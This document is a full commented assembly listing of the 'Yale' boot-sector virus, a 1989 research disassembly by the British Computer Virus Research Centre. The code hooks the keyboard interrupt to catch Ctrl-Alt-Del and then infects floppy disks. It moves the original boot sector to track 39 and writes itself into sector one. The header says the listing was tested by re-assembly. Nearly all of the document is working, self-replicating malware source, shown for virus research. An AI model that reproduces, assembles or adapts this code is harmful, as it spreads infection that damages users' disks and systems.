  page  65,132
  title  the 'yale' virus
; ษออออออออออออออออออออออออออออออออออออออออออออออออออออออออออออออออออออออออออป
; บ                 british computer virus research centre                   บ
; บ  12 guildford street,   brighton,   east sussex,   bn1 3ls,   england    บ
; บ  telephone:     domestic   0273-26105,   international  +44-273-26105    บ
; บ                                                                          บ
; บ                            the 'yale' virus                              บ
; บ                disassembled by joe hirst,      april 1989                บ
; บ                                                                          บ
; บ                      copyright (c) joe hirst 1989.                       บ
; บ                                                                          บ
; บ      this listing is only to be made available to virus researchers      บ
; บ                or software writers on a need-to-know basis.              บ
; ศออออออออออออออออออออออออออออออออออออออออออออออออออออออออออออออออออออออออออผ

  ; the virus consists of a boot sector only on a floppy disk.
  ; the original boot sector is kept at track thirty-nine, head zero,
  ; sector eight.

  ; the disassembly has been tested by re-assembly using masm 5.0
  ; note that this does not create an identical program, as the original
  ; appears to have been assembled with a86

  ; masm would not assemble the instruction at offset 003ch (7c3ch)
  ; this instruction is undefined on an 8088/8086, and illegal
  ; on a 80286/80386.

  ; the program requires an origin address of 7c00h for the first sector
  ; to load and run as a boot sector

  ; system variables are defined in either ram or boot (or both)
  ; depending on the segment used by the program

ram  segment at 400h

  ; system ram fields

  org  13h
bw0413  dw  ?      ; total ram size
  org  17h
bb0417  db  ?      ; key toggles
  org  72h
bw0472  dw  ?      ; system reset word

ram  ends

boot  segment at 0

  ; interrupt addresses

  org  24h
bw0024  dw  ?      ; interrupt 9 offset
bw0026  dw  ?      ; interrupt 9 segment
  org  64h
bw0064  dw  ?      ; interrupt 19h offset
bw0066  dw  ?      ; interrupt 19h segment

  ; system ram fields

  org  410h
dw0410  dw  ?      ; system configuration
  org  413h
dw0413  dw  ?      ; total ram size

  ; bios field

  org  0e502h
dwe502  dw  ?

boot  ends

code  segment byte public 'code'

  assume  cs:code,ds:nothing

start:  cli
  xor  ax,ax      ; \ set ss to zero
  mov  ss,ax      ; /
  mov  sp,7c00h    ; set stack before boot area
  sti
  assume  ds:ram
  mov  bx,0040h    ; \ address ram area
  mov  ds,bx      ; /
  mov  ax,bw0413    ; get size of ram
  mul  bx      ; convert to paragraphs
  sub  ax,07e0h    ; subtract address after boot area
  mov  es,ax      ; target segment
  assume  ds:code
  push  cs      ; \ set ds to cs
  pop  ds      ; /
  cmp  di,3456h    ; simulated system reset?
  jne  bp0010      ; branch if not
  dec  gennum[7c00h]    ; decrement generation number
bp0010:  mov  si,sp      ; \ address boot sector area
  mov  di,si      ; /
  mov  cx,0200h    ; 512 bytes to move
  cld
  repz  movsb      ; copy virus to high core
  mov  si,cx      ; address offset zero
  mov  di,7b80h    ; address interrupt save area
  mov  cx,0080h    ; 128 bytes to move
  repz  movsb      ; save first 32 interrupt pointers
  call  bp0030      ; install interrupt 9 routine
  push  es      ; \ transfer to high core
;  pop  cs      ; /
  db  0fh      ; this is the previous instruction
  push  ds      ; \ set es to ds
  pop  es      ; /
  mov  bx,sp      ; address boot sector area
  mov  dx,cx      ; a-drive, head zero
  mov  cx,2708h    ; track 39, sector 8
  mov  ax,0201h    ; read one sector
  int  13h      ; disk i/o
bp0020:  jb  bp0020      ; loop on error
  jmp  bp0190

  ; install interrupt 9 routine

bp0030:  dec  dw0413      ; decrement ram size
  mov  si,offset bw0024  ; address int 9 pointer
  mov  di,offset int_09+7c00h  ; target far jump
  mov  cx,4      ; 4 bytes to copy
  cli
  repz  movsb      ; copy far address
  mov  bw0024,offset bp0050+7c00h ; install new offset
  mov  bw0026,es    ; install new segment
  sti
  ret

  ; ctrl-alt-del depressed - acknowledge keyboard signal

bp0040:  in  al,61h      ; get port b
  mov  ah,al      ; save current state
  or  al,80h      ; turn top bit on
  out  61h,al      ; set port b
  xchg  al,ah      ; get original state
  out  61h,al      ; reset port b
  jmp  short bp0110

  ; format table for track 39, head zero, 8 sectors (unused)

  db  027h, 000h, 001h, 002h
  db  027h, 000h, 002h, 002h
  db  027h, 000h, 003h, 002h
  db  027h, 000h, 004h, 002h
  db  027h, 000h, 005h, 002h
  db  027h, 000h, 006h, 002h
  db  027h, 000h, 007h, 002h
  db  027h, 000h, 008h, 002h

  ; rubbish

  db  024h, 000h, 0adh, 07ch, 0a3h, 026h, 000h, 059h
  db  05fh, 05eh, 007h, 01fh, 058h, 09dh, 0eah, 011h
  db  011h, 011h, 011h

  ; interrupt 9 routine

bp0050:  pushf
  sti
  push  ax
  push  bx
  push  ds
  push  cs      ; \ set ds to cs
  pop  ds      ; /
  assume  ds:code
  mov  bx,kystat[7c00h]  ; get ctrl & alt key states
  in  al,60h      ; get keyboard token
  mov  ah,al      ; save keyboard token
  and  ax,887fh
  cmp  al,1dh      ; was key ctrl?
  jne  bp0060      ; branch if not
  mov  bl,ah      ; save ctrl key state
  jmp  short bp0080

bp0060:  cmp  al,38h      ; was key alt?
  jne  bp0070      ; branch if not
  mov  bh,ah      ; save alt key state
  jmp  short bp0080

bp0070:  cmp  bx,0808h    ; are ctrl & alt depressed?
  jne  bp0080      ; branch if not
  cmp  al,17h      ; is key i?
  je  bp0100      ; branch if yes
  cmp  al,53h      ; is key del?
  je  bp0040      ; branch if yes
bp0080:  mov  kystat[7c00h],bx  ; save ctrl & alt key states
bp0090:  pop  ds
  pop  bx
  pop  ax
  popf
  db  0eah      ; far jump to original int 9
int_09  dw  0e987h, 0f000h

  ; pass on ctrl-alt-i

bp0100:  jmp  bp0240      ; ctrl-alt-i

  ; ctrl-alt-del depressed - main processing

bp0110:  mov  dx,03d8h    ; vdu mode control address
  mov  ax,0800h    ; delay eight cycles
  out  dx,al      ; disable display
  call  bp0250      ; delay
  mov  kystat[7c00h],ax  ; reset ctrl & alt key states
  mov  al,3      ; mode three
  int  10h      ; vdu i/o
  mov  ah,2      ; set cursor address function
  xor  dx,dx      ; row zero, column zero
  mov  bh,dh      ; page zero
  int  10h      ; vdu i/o
  mov  ah,1      ; set cursor size function
  mov  cx,0607h    ; cursor lines 6 to 7
  int  10h      ; vdu i/o
  mov  ax,0420h    ; delay 4 cycles
  call  bp0250      ; delay
  cli
  out  20h,al      ; end of interrupt
  mov  es,cx      ; address segment zero
  mov  di,cx      ; address offset zero
  mov  si,7b80h    ; address interrupt save area
  mov  cx,0080h    ; 128 bytes to move
  cld
  repz  movsb      ; restore first 32 interrupt pointers
  mov  ds,cx      ; address zero
  mov  bw0064,offset bp0130+7c00h ; install int 19h offset
  mov  bw0066,cs    ; install int 19h segment
  assume  ds:ram
  mov  ax,0040h    ; \ address ram area
  mov  ds,ax      ; /
  mov  bb0417,ah    ; set key toggles off
  inc  bw0413      ; restore ram size
  push  ds
  assume  ds:boot
  mov  ax,0f000h    ; \ address bios
  mov  ds,ax      ; /
  cmp  dwe502,21e4h    ; is bios instruction  in  al,21h?
  pop  ds
  je  bp0120      ; branch if yes
  int  19h      ; disk bootstrap

bp0120:  db  0eah      ; far jump to bios routine
  dw  0e502h, 0f000h

  ; interrupt 19h routine

  assume  ds:boot
bp0130:  xor  ax,ax      ; \ set ds to zero
  mov  ds,ax      ; /
  mov  ax,dw0410    ; get system configuration
  test  al,1      ; is there a floppy disk
  jnz  bp0150      ; branch if yes
bp0140:  push  cs      ; \ set es to cs
  pop  es      ; /
  call  bp0030      ; install interrupt 9 routine
  int  18h      ; basica (ibm only)

bp0150:  mov  cx,4      ; retry four times
bp0160:  push  cx      ; save retry count
  mov  ah,0      ; reset disk sub-system
  int  13h      ; disk i/o
  jb  bp0170      ; branch if error
  mov  ax,0201h    ; read one sector
  push  ds      ; \ set es to ds
  pop  es      ; /
  mov  bx,7c00h    ; boot sector buffer
  mov  cx,1      ; track zero, sector one
  int  13h      ; disk i/o
bp0170:  pop  cx      ; retrieve retry count
  jnb  bp0180      ; branch if no error
  loop  bp0160      ; retry
  jmp  bp0140

bp0180:  cmp  di,3456h    ; simulated system reset?
  jne  bp0200      ; branch if not
bp0190:  db  0eah      ; far jump to boot sector area
  dw  7c00h, 0

bp0200:  mov  si,7c00h    ; boot sector area
  mov  cx,offset int_09  ; length to compare
  mov  di,si      ; virus offset
  push  cs      ; \ set es to cs
  pop  es      ; /
  cld
  repz  cmpsb      ; is boot sector infected?
  je  bp0220      ; branch if yes
  inc  es:gennum[7c00h]  ; increment generation number
  mov  bx,7c7ah    ; address format table
  mov  dx,0      ; head zero, drive zero
  mov  ch,27h      ; track 39
  mov  ah,5      ; format track 
  jmp  short bp0210    ; this line was probably an int 13h

  jb  bp0230      ; error branch for deleted int 13h
bp0210:  mov  es,dx      ; \ write from boot sector area
  mov  bx,7c00h    ; /
  mov  cl,8      ; sector eight
  mov  ax,0301h    ; write one sector
  int  13h      ; disk i/o
  push  cs      ; \ set es to cs
  pop  es      ; /
  jb  bp0230      ; branch if error
  mov  cx,1      ; track zero, sector one
  mov  ax,0301h    ; write one sector
  int  13h      ; disk i/o
  jb  bp0230      ; branch if error
bp0220:  mov  di,3456h    ; signal simulated system reset
  int  19h      ; disk bootstrap

bp0230:  call  bp0030      ; install interrupt 9 routine
  dec  es:gennum[7c00h]  ; decrement generation number
  jmp  bp0190

  ; ctrl-alt-i

  assume  ds:code
bp0240:  mov  kystat[7c00h],bx  ; save ctrl & alt key states
  mov  ax,gennum[7c00h]  ; get generation number
  assume  ds:ram
  mov  bx,0040h    ; \ address ram area
  mov  ds,bx      ; /
  mov  bw0472,ax    ; generation to system reset word
  jmp  bp0090      ; pass on to original interrupt

  ; delay

bp0250:  sub  cx,cx      ; maximum count
bp0260:  loop  bp0260      ; delay loop
  sub  ah,1      ; decrement count
  jnz  bp0260      ; repeat loop
  ret

  db  027h, 000h, 008h, 002h  ; last sector of format table
gennum  dw  016h      ; generation number
kystat  dw  0      ; ctrl & alt key states
  db  027h, 000h, 008h, 002h  ; last sector of format table

code  ends

  end  start
